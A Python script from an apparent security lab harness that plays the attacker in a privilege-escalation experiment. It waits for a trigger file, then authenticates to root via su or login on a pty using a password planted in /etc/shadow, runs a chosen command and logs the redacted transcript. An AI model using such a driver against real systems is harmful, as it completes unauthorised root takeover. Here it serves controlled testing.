#!/usr/bin/env python3
# E151 R2 attacker-side authentication driver (uid 2001), lab only.
#
# It runs BEFORE the root trace write (so it needs no sudo after /etc/shadow has
# been replaced) and waits for a trigger file.  It then authenticates to root with
# the password the attacker planted in /etc/shadow, either through:
#   --mode su    : su root -c '<cmd>'      (setuid, PAM)
#   --mode login : login on a fresh pty, typing user/password then <cmd>
# It records the whole pty transcript (password redacted), writes a done marker,
# and never uses the network.  The command it runs is chosen by the harness.
import argparse
import errno
import os
import pty
import select
import shutil
import subprocess
import sys
import time


def _wait_trigger(path, timeout, skip=None):
    end = time.time() + timeout
    while time.time() < end:
        if skip and os.path.exists(skip):
            return "skip"
        if os.path.exists(path):
            return "go"
        time.sleep(0.25)
    return "timeout"


def _drain(fd, buf, seconds):
    end = time.time() + seconds
    while time.time() < end:
        try:
            r, _, _ = select.select([fd], [], [], 0.2)
        except (OSError, ValueError):
            return buf
        if not r:
            continue
        try:
            d = os.read(fd, 4096)
        except OSError:
            return buf
        if not d:
            return buf
        buf += d
    return buf


def _reap(pid):
    # bounded reap: kill a child that is still waiting for input so the
    # transcript and the done marker are always written.
    try:
        for _ in range(20):
            w, st = os.waitpid(pid, os.WNOHANG)
            if w == pid:
                return st
            time.sleep(0.1)
        os.kill(pid, 9)
        return os.waitpid(pid, 0)[1]
    except (ChildProcessError, ProcessLookupError):
        return None


def run_su(user, pw, cmd, timeout):
    su = shutil.which("su") or "/bin/su"
    pid, fd = pty.fork()
    if pid == 0:
        try:
            os.execv(su, [su, user, "-c", cmd])
        except Exception:
            os._exit(127)
    out = b""
    sent = False
    status = None
    end = time.time() + timeout
    while time.time() < end:
        try:
            r, _, _ = select.select([fd], [], [], 0.25)
        except (OSError, ValueError):
            break
        if r:
            try:
                d = os.read(fd, 4096)
            except OSError as e:
                if e.errno == errno.EIO:
                    d = b""
                else:
                    d = b""
            if d:
                out += d
                if not sent and b"assword" in out.lower():
                    os.write(fd, (pw + "\n").encode())
                    sent = True
            else:
                break
        w, st = os.waitpid(pid, os.WNOHANG)
        if w == pid:
            status = st
            break
    if status is None:
        out = _drain(fd, out, 1.0)
        status = _reap(pid)
    return out, status, sent


def run_login(user, pw, cmd, timeout):
    login = shutil.which("login") or "/bin/login"
    pid, fd = pty.fork()
    if pid == 0:
        try:
            os.execv(login, [login])
        except Exception:
            os._exit(127)
    out = b""
    state = 0  # 0 wait login:, 1 wait password, 2 password sent
    status = None
    pw_sent_at = None
    end = time.time() + timeout
    while time.time() < end:
        try:
            r, _, _ = select.select([fd], [], [], 0.25)
        except (OSError, ValueError):
            break
        if r:
            try:
                d = os.read(fd, 4096)
            except OSError:
                d = b""
            if d:
                out += d
                low = out.lower()
                if state == 0 and b"login:" in low:
                    os.write(fd, (user + "\n").encode())
                    state = 1
                elif state == 1 and b"assword" in low:
                    os.write(fd, (pw + "\n").encode())
                    state = 2
                    pw_sent_at = time.time()
            else:
                break
        if state == 2 and pw_sent_at is not None and time.time() - pw_sent_at > 1.5:
            os.write(fd, (cmd + "\nexit\n").encode())
            state = 3
        w, st = os.waitpid(pid, os.WNOHANG)
        if w == pid:
            status = st
            break
    if status is None:
        out = _drain(fd, out, 1.0)
        status = _reap(pid)
    return out, status, True



def run_sudo(user, cmd, timeout):
    """E151 R3: run `sudo -n -u <user> <cmd>` as the attacker (no pty needed).
    Records rc/stdout/stderr so the harness can report the sudoers rejection."""
    try:
        r = subprocess.run(["sudo", "-n", "-u", user, "/bin/sh", "-c", cmd],
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=timeout)
        out = b"SUDO_RC=%d\n" % r.returncode + r.stdout + b"\n--stderr--\n" + r.stderr
        return out, r.returncode, True
    except Exception as e:
        return ("SUDO_EXCEPTION=%r\n" % (e,)).encode(), None, True


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["su", "login", "sudo"], required=True)
    ap.add_argument("--user", default="root")
    ap.add_argument("--pass", dest="pw", required=True)
    ap.add_argument("--cmd", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--trigger", required=True)
    ap.add_argument("--done", required=True)
    ap.add_argument("--timeout", type=float, default=45.0)
    ap.add_argument("--trigger-timeout", type=float, default=180.0)
    ap.add_argument("--skip", default="")
    a = ap.parse_args()

    out = b""
    status = None
    try:
        verdict = _wait_trigger(a.trigger, a.trigger_timeout, a.skip or None)
        if verdict == "skip":
            out = b"DRIVER_SKIPPED\n"
        elif verdict == "timeout":
            out = b"DRIVER_NO_TRIGGER\n"
        else:
            if a.mode == "su":
                out, status, _ = run_su(a.user, a.pw, a.cmd, a.timeout)
            elif a.mode == "login":
                out, status, _ = run_login(a.user, a.pw, a.cmd, a.timeout)
            else:
                out, status, _ = run_sudo(a.user, a.cmd, a.timeout)
    except Exception as e:  # never lose the transcript on a harness bug
        out += ("\nDRIVER_EXCEPTION=%r\n" % (e,)).encode()
    out = out.replace(a.pw.encode(), b"***")
    try:
        with open(a.out, "wb") as f:
            f.write(out)
        os.chmod(a.out, 0o644)
    except Exception:
        pass
    with open(a.done, "w") as f:
        f.write("mode=%s status=%s\n" % (a.mode, status))
    print("DRIVER_MODE=%s STATUS=%s BYTES=%d" % (a.mode, status, len(out)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
